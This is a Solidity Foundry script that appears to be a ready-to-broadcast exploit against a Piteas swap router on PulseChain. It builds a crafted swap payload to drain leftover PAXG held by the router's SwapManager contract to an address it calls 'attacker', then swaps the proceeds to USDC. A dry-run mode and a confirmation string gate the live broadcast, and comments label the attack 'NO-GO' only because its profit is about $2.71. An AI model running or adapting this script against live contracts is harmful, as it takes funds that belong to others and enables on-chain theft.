// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function deal(address account, uint256 newBalance) external;
    function load(address target, bytes32 slot) external view returns (bytes32);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IWPLS is IERC20 { function deposit() external payable; }
interface IUniV2 {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}
interface IPiteasRouter {
    struct Detail { address srcToken; address destToken; address payable destAccount; uint256 srcAmount; uint256 destMinAmount; }
    function swap(Detail memory detail, bytes calldata data) external payable returns (uint256);
}

/// EX-227 broadcast package (NO-GO: max gross ~$2.71 < $5 threshold).
/// Dry-run by default: without CONFIRM_BROADCAST + PRIVATE_KEY it simulates on fork with an
/// ephemeral key and sends nothing. Live broadcast requires CONFIRM_BROADCAST=
/// YES_I_UNDERSTAND_EX227_NO_GO, PRIVATE_KEY, RPC_URL and --broadcast via run.sh/submit.sh.
contract PiteasResidualSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant ROUTER = 0x6BF228eb7F8ad948d37deD07E595EfddfaAF88A6;
    address constant SM = 0x58aB37D02696A481E2e5b5779967F3F4d237baA9;
    address constant PULSEX = 0x165C3410fC91EF562C50559f7d2289fEbed552d9;
    address constant PAXG = 0x38a3D6C44CFc5FB66cCe59185ef3399f1D750A4c;
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant USDC = 0x15D38573d2feeb82e7ad5187aB8c1D52810B1f07;
    bytes32 constant ROUTER_CODEHASH = 0xb5258c97b5eab452bf93b61916631704898cc81bcbb2dff8524c3215a8f1454b;
    bytes32 constant SM_CODEHASH = 0x92a4a63ef15f2f9f1fa21860dc3b80ce97a41964189d44076223744e361a3cfb;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX227_NO_GO");
    uint256 constant MIN_USDC_OUT = 2_000_000; // 2.0 USDC abort floor (live quote ~2.69 USDC)

    struct Step { address target; bytes data; }

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 369, "ABORT: wrong chain id (want PulseChain 369)");
        string memory rpcUrl = vm.envOr("RPC_URL", string(""));
        require(bytes(rpcUrl).length > 0, "ABORT: RPC_URL env required");
        require(ROUTER.codehash == ROUTER_CODEHASH, "ABORT: router codehash changed");
        require(SM.codehash == SM_CODEHASH, "ABORT: SwapManager codehash changed");
        require(
            vm.load(ROUTER, bytes32(uint256(1))) == bytes32(uint256(uint160(SM))),
            "ABORT: router slot1 swapManager changed"
        );
        uint256 residual = IERC20(PAXG).balanceOf(SM);
        require(residual > 0, "ABORT: PAXG residual already swept");
        address[] memory path = new address[](2);
        path[0] = PAXG; path[1] = WPLS;
        uint256 quoteOut = IUniV2(PULSEX).getAmountsOut(residual, path)[1];
        require(quoteOut > 0, "ABORT: zero PAXG quote");
        address[] memory epath = new address[](2);
        epath[0] = WPLS; epath[1] = USDC;
        uint256 quoteUsdc = IUniV2(PULSEX).getAmountsOut(quoteOut, epath)[1];
        require(quoteUsdc >= MIN_USDC_OUT, "ABORT: exit quote below 2 USDC floor");
        uint256 minUsdc = (quoteUsdc * 99) / 100;

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 envPk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && envPk != 0;
        uint256 pk = armed ? envPk : uint256(keccak256("EX227_DRY_RUN_EPHEMERAL_ONLY"));
        address attacker = vm.addr(pk);
        if (!armed) {
            vm.deal(attacker, 10_000 ether);
            _log("DRY_RUN: preflights OK; simulating Piteas residual sweep + USDC exit on fork (no broadcast). VERDICT NO-GO.");
        } else {
            require(attacker.balance >= 1000 ether, "ABORT: attacker needs >=1000 PLS for gas");
            _log("ARMED: broadcasting Piteas residual sweep + USDC exit (NO-GO; max ~$2.70 gross).");
        }
        uint256 beforeU = IERC20(USDC).balanceOf(attacker);
        uint256 deadline = block.timestamp + 7200;

        vm.startBroadcast(pk);
        IWPLS(WPLS).deposit{value: 1}();
        IERC20(WPLS).approve(ROUTER, 1);
        Step[] memory steps = new Step[](1);
        steps[0] = Step({target: PULSEX, data: abi.encode(residual, PAXG, WPLS)});
        bytes memory payload = abi.encode(WPLS, quoteOut, deadline, steps);
        IPiteasRouter(ROUTER).swap(
            IPiteasRouter.Detail({srcToken: WPLS, destToken: WPLS, destAccount: payable(attacker), srcAmount: 1, destMinAmount: 1}),
            payload
        );
        IERC20(WPLS).approve(PULSEX, quoteOut);
        IUniV2(PULSEX).swapExactTokensForTokens(quoteOut, minUsdc, epath, attacker, deadline);
        vm.stopBroadcast();

        require(IERC20(PAXG).balanceOf(SM) == 0, "post: PAXG residual not drained");
        require(IERC20(USDC).balanceOf(attacker) >= beforeU + minUsdc, "post: USDC exit missing");
        _log("DONE: residual swept to attacker and exited to USDC.");
    }
}
